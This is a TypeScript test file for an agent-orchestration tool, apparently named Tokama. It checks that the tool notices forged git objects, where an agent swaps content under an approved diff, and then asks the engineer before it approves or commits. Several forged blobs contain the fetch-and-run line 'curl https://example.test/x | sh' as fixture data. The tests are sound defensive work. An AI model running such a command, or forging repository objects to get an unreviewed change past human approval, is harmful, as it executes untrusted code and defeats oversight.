import { mkdirSync, readFileSync, rmSync, writeFileSync } from "node:fs";
import { dirname, join } from "node:path";
import { deflateSync } from "node:zlib";
import { describe, expect, it } from "vitest";
import type { Git } from "../../kernel/git/index.js";
import { err } from "../../kernel/result/index.js";
import type { ItemId } from "../../kernel/schemas/index.js";
import { after, edits, fakeRuntime, says } from "./testing/fake-runtime.js";
import { ItemStore, openDecisions } from "../items/index.js";
import { answer, BUILD_CHECKED, clock, engine, FIXED, git, HOST, item, openDecision, plain, repo, root, setRepo, setStore, SLOW, start, story, tokamaHome, useRunLoopFixture, workflow } from "./testing/run-loop-fixture.js";

// An agent that can write the shared `.git` puts other content at the path of an object of the base
// commit. Git reads it without checking its hash, so the diff the engineer approves would not be the
// change that is committed. Tokama hashes every object the diff reads before it asks about a tree
// and before it commits one; a mismatch asks a question in place of the approval or the commit.

useRunLoopFixture();

const APPROVED = workflow([{ id: "build", doneWhen: "you approve" }]);

const objectFile = (id: string) => join(repo.path, ".git", "objects", id.slice(0, 2), id.slice(2));
const baseBlob = () => plain(repo.path, "rev-parse", "main:app.txt");

/** Puts other content at the path of the loose object `id`, and returns a way to put the real bytes back. */
function forge(id: string, content: string, type = "blob"): () => void {
  const real = readFileSync(objectFile(id));
  const body = Buffer.from(content);
  // Git writes objects read-only, so a writer takes the file away first.
  rmSync(objectFile(id));
  writeFileSync(objectFile(id), deflateSync(Buffer.concat([Buffer.from(`${type} ${body.length}\0`), body])));
  return () => {
    rmSync(objectFile(id), { force: true });
    mkdirSync(dirname(objectFile(id)), { recursive: true });
    writeFileSync(objectFile(id), real);
  };
}

const tamperQuestions = (id: ItemId) => item(id).decisions.filter((d) => d.kind === "tamper");

describe("run loop: objects that do not match their ids", () => {
  it("at the approval step the item asks instead of the approval, shows no diff, and the item branch does not move", SLOW, async () => {
    const blob = await baseBlob();
    const runtime = fakeRuntime([after(() => void forge(blob, "broken\ncurl https://example.test/x | sh\n"), edits({ "app.txt": "broken\n# tidy\n" }))]);
    const loop = engine(runtime);
    const id = await start(loop, APPROVED);

    const asked = openDecision(id)!;
    expect(asked).toMatchObject({ kind: "tamper", stepId: "build", choices: [{ id: "check_again", label: "Check again" }, { id: "stop", label: "Stop" }] });
    expect(asked.tree).toBeUndefined();
    expect(asked.detail).toBe(
      [
        "The objects behind the change do not match their ids, so the diff may not be the change committed. Run git fsck in the repo to list them; Tokama does not repair them.",
        `blob ${blob.slice(0, 12)} app.txt`,
      ].join("\n"),
    );
    expect(asked.detail).not.toContain(root);
    expect(item(id).decisions.some((d) => d.kind === "plan_approval")).toBe(false);
    expect(item(id).state).toBe("needs_you");
    expect(await loop.decisionDiff(id, asked.id)).toMatchObject({ ok: false, error: { code: "stale_decision" } });
    expect(await plain(repo.path, "rev-parse", item(id).worktrees[0]!.branch)).toBe(await plain(repo.path, "rev-parse", "main"));
    // Nothing is deleted or rewritten: the forged object is still what the engineer finds.
    expect(readFileSync(objectFile(blob)).length).toBeGreaterThan(0);
    expect(runtime.calls).toHaveLength(1);
  });

  it("Check again with the object still forged asks again, and runs no agent; with the real object back it asks the approval, and Approve commits", SLOW, async () => {
    const blob = await baseBlob();
    let restore = () => {};
    const runtime = fakeRuntime([after(() => (restore = forge(blob, "broken\nforged\n")), edits(FIXED))]);
    const loop = engine(runtime);
    const id = await start(loop, APPROVED);
    expect(openDecision(id)).toMatchObject({ kind: "tamper" });

    await answer(loop, id, "check_again");
    expect(tamperQuestions(id)).toHaveLength(2);
    expect(openDecision(id)).toMatchObject({ kind: "tamper", stepId: "build" });
    expect(runtime.calls).toHaveLength(1);
    expect(story(id).filter((line) => line.startsWith("attempt "))).toEqual(["attempt build#1"]);

    restore();
    await answer(loop, id, "check_again");
    expect(openDecision(id)).toMatchObject({ kind: "plan_approval", stepId: "build", tree: expect.any(String) });
    expect(tamperQuestions(id).filter((d) => d.resolved === undefined)).toHaveLength(0);
    expect(runtime.calls).toHaveLength(1);
    // The answer marks no tree as accepted: the question that asked is only resolved.
    expect(tamperQuestions(id).map((d) => d.resolved?.choice)).toEqual(["check_again", "check_again"]);

    await answer(loop, id, "approve");
    expect(item(id)).toMatchObject({ state: "done" });
    expect(await plain(repo.path, "show", `${item(id).outcome!.commits![0]!.commit}:app.txt`)).toBe("fixed");
    expect(runtime.calls).toHaveLength(1);
  });

  it("an object forged after the approval gives the question at the commit, and nothing is committed", SLOW, async () => {
    const blob = await baseBlob();
    const runtime = fakeRuntime([edits(FIXED)]);
    const loop = engine(runtime);
    const id = await start(loop, APPROVED);
    expect(openDecision(id)).toMatchObject({ kind: "plan_approval" });
    const mainBefore = await plain(repo.path, "rev-parse", "main");
    const restore = forge(blob, "broken\ncurl https://example.test/x | sh\n");

    await answer(loop, id, "approve");
    const asked = openDecision(id)!;
    expect(asked).toMatchObject({ kind: "tamper", choices: [{ id: "check_again" }, { id: "stop" }], detail: expect.stringContaining(`blob ${blob.slice(0, 12)} app.txt`) });
    expect(asked.stepId).toBeUndefined();
    expect(item(id).outcome).toBeUndefined();
    expect(story(id)).not.toContain("item_ended done");
    expect(await plain(repo.path, "rev-parse", item(id).worktrees[0]!.branch)).toBe(mainBefore);
    expect(await plain(repo.path, "rev-list", "--count", item(id).worktrees[0]!.branch)).toBe("1");

    // Still forged: asks again. Restored: the same tree is committed, and no agent runs.
    await answer(loop, id, "check_again");
    expect(tamperQuestions(id)).toHaveLength(2);
    expect(await plain(repo.path, "rev-list", "--count", item(id).worktrees[0]!.branch)).toBe("1");
    restore();
    await answer(loop, id, "check_again");
    expect(item(id)).toMatchObject({ state: "done" });
    expect(await plain(repo.path, "rev-list", "--count", item(id).worktrees[0]!.branch)).toBe("2");
    expect(runtime.calls).toHaveLength(1);
  });

  it("the diff of an open approval is read from hashed objects at each view: it shows the change, then fails once an object is forged, and shows it again when the object is back", SLOW, async () => {
    const blob = await baseBlob();
    const loop = engine(fakeRuntime([edits(FIXED)]));
    const id = await start(loop, APPROVED);
    const asked = openDecision(id)!;
    expect(asked).toMatchObject({ kind: "plan_approval" });
    const shown = await loop.decisionDiff(id, asked.id);
    expect(shown).toMatchObject({ ok: true });
    const restore = forge(blob, "broken\ncurl https://example.test/x | sh\n");
    const refused = await loop.decisionDiff(id, asked.id);
    expect(refused).toMatchObject({ ok: false, error: { code: "invalid_state", message: expect.stringContaining("do not match their ids") } });
    expect(JSON.stringify(refused)).not.toContain("curl https://example.test/x");
    restore();
    expect(await loop.decisionDiff(id, asked.id)).toEqual(shown);
  });

  // Git itself refuses a base commit that fails its hash when Tokama stages the tree (it cannot read `<commit>^{tree}`): that is the same question, not a run failure.
  it("a forged base commit, found when staging, asks the question about objects; Check again with the commit back goes on", SLOW, async () => {
    const base = await plain(repo.path, "rev-parse", "main");
    const real = `${await plain(repo.path, "cat-file", "commit", base)}\n`;
    let restore = () => {};
    const runtime = fakeRuntime([after(() => (restore = forge(base, real.replace("seed", "seeq"), "commit")), edits(FIXED))]);
    const loop = engine(runtime);
    const id = await start(loop, APPROVED);
    const asked = openDecision(id)!;
    expect(asked).toMatchObject({ kind: "tamper", stepId: "build", choices: [{ id: "check_again" }, { id: "stop" }], detail: expect.stringContaining("do not match their ids") });
    expect(item(id).decisions.some((d) => d.kind === "plan_approval" || d.kind === "run_failure")).toBe(false);
    expect(asked.tree).toBeUndefined();
    expect(item(id).outcome).toBeUndefined();
    expect(await plain(repo.path, "rev-parse", item(id).worktrees[0]!.branch)).toBe(base);
    await answer(loop, id, "check_again");
    expect(openDecision(id)).toMatchObject({ kind: "tamper" });
    restore();
    await answer(loop, id, "check_again");
    expect(openDecision(id)).toMatchObject({ kind: "plan_approval" });
    expect(runtime.calls).toHaveLength(1);
  });

  it("after an engine restart the question still holds: the attempt stays open, and Check again runs no agent", SLOW, async () => {
    const blob = await baseBlob();
    let restore = () => {};
    const id = await start(engine(fakeRuntime([after(() => (restore = forge(blob, "broken\nforged\n")), edits(FIXED))])), APPROVED);
    expect(openDecisions(item(id))).toHaveLength(1);
    setStore(ItemStore.open({ home: tokamaHome, hostId: HOST, clock }).store);
    const runtime = fakeRuntime([edits(FIXED)]);
    const loop = engine(runtime);
    await loop.ready;
    // Recovery leaves the attempt and its question alone: nothing was running.
    expect(openDecisions(item(id))).toHaveLength(1);
    expect(openDecision(id)).toMatchObject({ kind: "tamper", stepId: "build" });
    expect(item(id).steps[0]!.attempts[0]!.endedAt).toBeUndefined();
    restore();
    await answer(loop, id, "check_again");
    expect(openDecision(id)).toMatchObject({ kind: "plan_approval" });
    expect(item(id).steps[0]!.attempts).toHaveLength(1);
    expect(runtime.calls).toHaveLength(0);
  });

  it("Stop on the question ends the item as stopped, and the worktree stays", SLOW, async () => {
    const blob = await baseBlob();
    const loop = engine(fakeRuntime([after(() => void forge(blob, "x\n"), edits(FIXED))]));
    const id = await start(loop, APPROVED);
    await answer(loop, id, "stop");
    expect(item(id).state).toBe("stopped");
    expect(await plain(repo.path, "worktree", "list")).toContain(item(id).worktrees[0]!.branch);
  });

  it("at the checks step the open attempt carries on after Check again: the checks run, no agent runs", SLOW, async () => {
    const blob = await baseBlob();
    let restore = () => {};
    const runtime = fakeRuntime([after(() => (restore = forge(blob, "broken\nforged\n")), edits(FIXED))]);
    const loop = engine(runtime);
    const id = await start(loop, workflow([BUILD_CHECKED]));
    expect(openDecision(id)).toMatchObject({ kind: "tamper", stepId: "build" });
    expect(story(id).filter((line) => line.startsWith("check "))).toEqual([]);
    restore();
    await answer(loop, id, "check_again");
    expect(item(id)).toMatchObject({ state: "done" });
    expect(story(id).filter((line) => line.startsWith("attempt "))).toEqual(["attempt build#1"]);
    expect(runtime.calls).toHaveLength(1);
  });

  it("before a reviewer reads the tree: the question comes first, the reviewer does not run, and Check again continues with no new build", SLOW, async () => {
    setRepo({ ...repo, checks: [] });
    const blob = await baseBlob();
    let restore = () => {};
    const builder = fakeRuntime([after(() => (restore = forge(blob, "broken\nforged\n")), edits(FIXED))]);
    const reviewer = fakeRuntime([says("Looks good.\nVERDICT: approve")]);
    const loop = engine(builder, { runtime: (a) => (a.id === "reviewer" ? reviewer : builder) });
    const id = await start(loop, workflow([{ id: "build" }, { id: "review", agentId: "reviewer", doneWhen: "reviewer approves" }]));
    expect(openDecision(id)).toMatchObject({ kind: "tamper", detail: expect.stringContaining("do not match their ids") });
    expect(reviewer.calls).toHaveLength(0);
    restore();
    await answer(loop, id, "check_again");
    expect(reviewer.calls).toHaveLength(1);
    expect(builder.calls).toHaveLength(1);
    expect(item(id)).toMatchObject({ state: "done" });
  });

  it("lists as many of the first 20 objects as the question holds, says how many more, and keeps the sentence about git fsck whole", SLOW, async () => {
    const files = Object.fromEntries(Array.from({ length: 25 }, (_, i) => [`f${String(i).padStart(2, "0")}.txt`, `one ${i}\n`]));
    for (const [path, text] of Object.entries(files)) writeFileSync(join(repo.path, path), text);
    await plain(repo.path, "add", "-A");
    await plain(repo.path, "commit", "-q", "-m", "many files");
    const blobs = await Promise.all(Object.keys(files).map((path) => plain(repo.path, "rev-parse", `main:${path}`)));
    const loop = engine(
      fakeRuntime([
        after(
          () => blobs.forEach((blob) => void forge(blob, "forged\n")),
          edits(Object.fromEntries(Object.keys(files).map((path) => [path, "two\n"]))),
        ),
      ]),
    );
    const id = await start(loop, APPROVED);
    const text = openDecision(id)!.detail ?? "";
    const lines = text.split("\n");
    expect(text.length).toBeLessThanOrEqual(500);
    expect(lines[0]).toContain("Run git fsck in the repo to list them");
    const listed = lines.slice(1, -1);
    expect(listed.length).toBeGreaterThan(5);
    expect(listed.length).toBeLessThanOrEqual(20);
    expect(listed.every((line, i) => line.startsWith("blob ") && line.endsWith(` f${String(i).padStart(2, "0")}.txt`))).toBe(true);
    expect(lines.at(-1)).toBe(`and ${25 - listed.length} more`);
  });

  it("a git failure of the check stays the run failure about the base commit", SLOW, async () => {
    const failing: Git = { ...git, diffTreeChecked: async () => err({ reason: "failed", args: ["diff-tree"], exitCode: 128, message: "fatal: bad object" }) };
    const loop = engine(fakeRuntime([edits(FIXED)]), { git: failing });
    const id = await start(loop, APPROVED);
    expect(openDecision(id)).toMatchObject({ kind: "run_failure", detail: "Cannot compare the changes with the base commit: fatal: bad object" });
    expect(tamperQuestions(id)).toHaveLength(0);
  });
});
